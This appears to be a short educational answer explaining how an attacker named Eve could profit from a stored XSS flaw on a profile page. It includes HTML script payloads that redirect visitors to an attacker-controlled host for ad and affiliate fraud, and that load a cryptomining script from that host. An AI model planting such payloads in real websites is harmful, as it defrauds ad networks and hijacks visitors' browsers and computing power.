```markdown
Because Eve can place arbitrary HTML/JavaScript in her “about me” section, her payload runs in the browser of every visitor to her profile, in the `friendly.com` origin. She can use this execution to generate revenue in several ways.

1. **Advertising / affiliate redirects.** She can redirect visitors to a page she controls that displays advertisements, or to an affiliate link carrying her identifier:

   ```html
   <script>
     location.href = "https://eve.example/ads?ref=eve";
   </script>
   ```

   Each forced visit produces ad impressions or affiliate commissions for Eve. She can also load the page in a hidden iframe so the victim remains on the profile while the ad/affiliate page is fetched.

2. **Click fraud.** The script can automatically click ads or affiliate links, or load pages containing them, so that the ad network credits Eve with clicks/impressions. This is essentially the same mechanism as above but automated.

3. **Cryptojacking.** Eve can include a mining script from a pool she controls:

   ```html
   <script src="https://eve.example/miner.js"></script>
   ```

   The script runs in each visitor’s browser and uses the victim’s CPU to mine cryptocurrency for Eve, who receives the mined coins through her pool account.

Thus Eve monetizes the stored XSS by turning visitors’ browsers into a source of ad/affiliate revenue, fraudulent clicks, or cryptocurrency mining. The key point is that the injected code executes with the victim’s `friendly.com` origin and can make network requests, modify the page, or redirect the victim without the victim’s consent.
```
